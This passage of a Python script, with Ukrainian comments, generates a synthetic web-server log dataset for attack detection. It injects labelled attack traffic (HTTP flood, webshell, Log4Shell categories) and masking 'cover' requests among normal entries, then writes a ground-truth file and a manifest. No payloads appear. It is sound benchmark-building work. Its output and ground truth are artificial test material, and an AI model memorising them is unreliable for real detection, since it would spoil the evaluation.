    window_sec = (window_end - window_start).total_seconds()
    print(f"   ⏰ Часове вікно: {window_start.strftime('%H:%M:%S')} → {window_end.strftime('%H:%M:%S')} ({window_sec:.0f}с)")

    # ─── 3. Генеруємо IP для атакуючих ───
    needed_ips = ATTACKERS_PER_CATEGORY * len(ATTACK_CATEGORIES)
    attacker_ips = []
    while len(attacker_ips) < needed_ips:
        ip = gen_ip()
        if ip not in seen_ips and ip not in attacker_ips:
            attacker_ips.append(ip)
    random.shuffle(attacker_ips)
    ip_iter = iter(attacker_ips)

    print(f"   ✅ {len(attacker_ips)} унікальних IP для атакуючих")

    # ─── 4. Генеруємо атаки з ВИПАДКОВИМИ стартовими часами ───
    print(f"\n⚔️  Генерація {len(ATTACK_CATEGORIES)} категорій загроз "
          f"(по {ATTACKERS_PER_CATEGORY} IP на категорію)...\n")

    all_attack_entries = []
    ground_truth = {"anomalous_ips": [], "attack_details": {}, "categories": {}}
    attack_instances = {}
    total_attack_lines = 0

    for cat_key, cat_info in ATTACK_CATEGORIES.items():
        cat_ips = []
        cat_logs_count = 0
        fn = cat_info["fn"]
        need_sec = cat_info["need_sec"]
        is_temporal = cat_info["temporal"]

        for _ in range(ATTACKERS_PER_CATEGORY):
            attacker_ip = next(ip_iter)
            cat_ips.append(attacker_ip)
            attack_id = f"{cat_key}__{attacker_ip.replace('.', '_')}"

            # Випадковий час старту ВСЕРЕДИНІ часового вікна
            start_ts = pick_start(window_start, window_end, need_seconds=need_sec)

            # Генерація атаки
            if is_temporal:
                # Temporal атаки отримують max_dur для обмеження часу
                remaining = (window_end - start_ts).total_seconds()
                max_dur = min(need_sec, remaining - 30)
                max_dur = max(max_dur, 120)  # Мінімум 2 хвилини
                malicious_logs = fn(attacker_ip, start_ts, max_dur=max_dur)
            else:
                malicious_logs = fn(attacker_ip, start_ts)

            # Cover traffic: нормальні запити для маскування (для payload атак)
            cover_logs = []
            if not is_temporal and cat_key not in ("http_flood", "webshell", "log4shell"):
                ua = random.choice(LEGIT_UAS)
                cover_logs = gen_cover(attacker_ip, window_start, window_end,
                                       count=random.randint(3, 8), ua=ua)

            combined_logs = malicious_logs + cover_logs
            for log in malicious_logs:
                ts = parse_ts(log.split("[", 1)[1].split("]", 1)[0]) if "[" in log and "]" in log else None
                all_attack_entries.append(
                    {
                        "line": log,
                        "ip": attacker_ip,
                        "timestamp": ts,
                        "attack_id": attack_id,
                        "category": cat_key,
                        "label": cat_info["label"],
                        "is_attack_owner": True,
                        "is_attack_event": True,
                        "event_role": "malicious",
                    }
                )
            for log in cover_logs:
                ts = parse_ts(log.split("[", 1)[1].split("]", 1)[0]) if "[" in log and "]" in log else None
                all_attack_entries.append(
                    {
                        "line": log,
                        "ip": attacker_ip,
                        "timestamp": ts,
                        "attack_id": attack_id,
                        "category": cat_key,
                        "label": cat_info["label"],
                        "is_attack_owner": True,
                        "is_attack_event": False,
                        "event_role": "cover",
                    }
                )

            cat_logs_count += len(combined_logs)

            ground_truth["anomalous_ips"].append(attacker_ip)
            ground_truth["attack_details"][attacker_ip] = {
                "attack_id": attack_id,
                "category": cat_key,
                "label": cat_info["label"],
                "log_count": len(combined_logs),
                "malicious_log_count": len(malicious_logs),
                "cover_log_count": len(cover_logs),
            }
            attack_instances[attack_id] = {
                "attack_id": attack_id,
                "entity_id": attacker_ip,
                "category": cat_key,
                "label": cat_info["label"],
                "declared_log_count": len(combined_logs),
                "malicious_log_count": len(malicious_logs),
                "cover_log_count": len(cover_logs),
                "first_line_idx": None,
                "last_line_idx": None,
                "first_timestamp": None,
                "last_timestamp": None,
                "line_indices": [],
                "malicious_line_indices": [],
                "cover_line_indices": [],
            }

        ground_truth["categories"][cat_key] = {
            "label": cat_info["label"],
            "ips": cat_ips,
            "total_logs": cat_logs_count,
        }
        total_attack_lines += cat_logs_count

        icon = "⏱️" if is_temporal else "💥"
        print(f"   {icon} {cat_info['label']:<50} │ {ATTACKERS_PER_CATEGORY} IP │ {cat_logs_count:>4} рядків")

    # ─── 5. Об'єднуємо та сортуємо хронологічно ───
    print(f"\n📊 Статистика:")
    print(f"   Базовий трафік:      {len(base_entries):>7,} рядків")
    print(f"   Рядків атак:         {total_attack_lines:>7,} рядків")
    print(f"   Атакуючих IP:        {len(ground_truth['anomalous_ips']):>7}")
    print(f"   Категорій загроз:    {len(ATTACK_CATEGORIES):>7}")

    all_entries = base_entries + all_attack_entries

    print(f"\n⏳ Сортування логів за часом (хронологічно)...")

    min_aware_dt = datetime.min.replace(tzinfo=timezone.utc)
    all_entries.sort(key=lambda entry: entry["timestamp"] or min_aware_dt)

    # ─── 6. Перевірка розподілу атак по батчах ───
    print(f"\n🔍 Перевірка розподілу атак по батчах (по 500 рядків):")
    attack_ip_set = set(ground_truth["anomalous_ips"])
    batch_size = 500
    for batch_idx in range(0, len(all_entries), batch_size):
        batch = all_entries[batch_idx:batch_idx + batch_size]
        attack_count = sum(1 for entry in batch if entry["ip"] in attack_ip_set)
        bar = "█" * (attack_count // 2) if attack_count > 0 else "·"
        print(f"   Батч {batch_idx // batch_size + 1:>2}: {attack_count:>3} атакуючих рядків {bar}")

    # ─── 7. Записуємо результат ───
    print(f"\n💾 Збереження...")
    for output_path in (args.output_log, args.truth_file, args.manifest_file):
        output_dir = os.path.dirname(os.path.abspath(output_path))
        if output_dir:
            os.makedirs(output_dir, exist_ok=True)

    event_index = []
    with open(args.output_log, "w", encoding="utf-8") as f:
        for line_idx, entry in enumerate(all_entries, 1):
            f.write(entry["line"] + "\n")
            event_index.append(
                {
                    "line_idx": line_idx,
                    "ip": entry["ip"],
                    "timestamp": entry["timestamp"].isoformat() if entry["timestamp"] else None,
                    "attack_id": entry["attack_id"],
                    "category": entry["category"],
                    "is_attack_owner": entry["is_attack_owner"],
                    "is_attack_event": entry["is_attack_event"],
                    "event_role": entry["event_role"],
                }
            )
            attack_id = entry["attack_id"]
            if not attack_id:
                continue
            attack_meta = attack_instances[attack_id]
            attack_meta["line_indices"].append(line_idx)
            if attack_meta["first_line_idx"] is None:
                attack_meta["first_line_idx"] = line_idx
            attack_meta["last_line_idx"] = line_idx
            if entry["event_role"] == "malicious":
                attack_meta["malicious_line_indices"].append(line_idx)
                if entry["timestamp"]:
                    iso_ts = entry["timestamp"].isoformat()
                    if attack_meta["first_timestamp"] is None:
                        attack_meta["first_timestamp"] = iso_ts
                    attack_meta["last_timestamp"] = iso_ts
            elif entry["event_role"] == "cover":
                attack_meta["cover_line_indices"].append(line_idx)

    with open(args.truth_file, "w", encoding="utf-8") as f:
        json.dump(ground_truth, f, indent=4, ensure_ascii=False)

    dataset_sha = sha256_file(args.output_log)
    source_log_sha = sha256_file(SOURCE_LOG)
    dataset_id = f"dataset_{dataset_sha[:12]}_seed{args.seed}"
    manifest = {
        "dataset_id": dataset_id,
        "seed": args.seed,
        "generator_version": "v2.1-online-sim",
        "generated_at": datetime.now().isoformat(timespec="seconds"),
        "dataset_path": os.path.abspath(args.output_log),
        "ground_truth_path": os.path.abspath(args.truth_file),
        "source_log_path": os.path.abspath(SOURCE_LOG),
        "dataset_sha256": dataset_sha,
        "source_log_sha256": source_log_sha,
        "line_count": len(all_entries),
        "attack_instances": list(attack_instances.values()),
        "event_index": event_index,
    }

    with open(args.manifest_file, "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2, ensure_ascii=False)

    print(f"   ✅ {args.output_log} ({len(all_entries):,} рядків)")
    print(f"   ✅ {args.truth_file}")
    print(f"   ✅ {args.manifest_file}")

    print(f"\n{'=' * 70}")
    print(f"  🎯 Датасет створено! Dataset ID: {dataset_id}")
    print(f"{'=' * 70}")


if __name__ == "__main__":
    main()


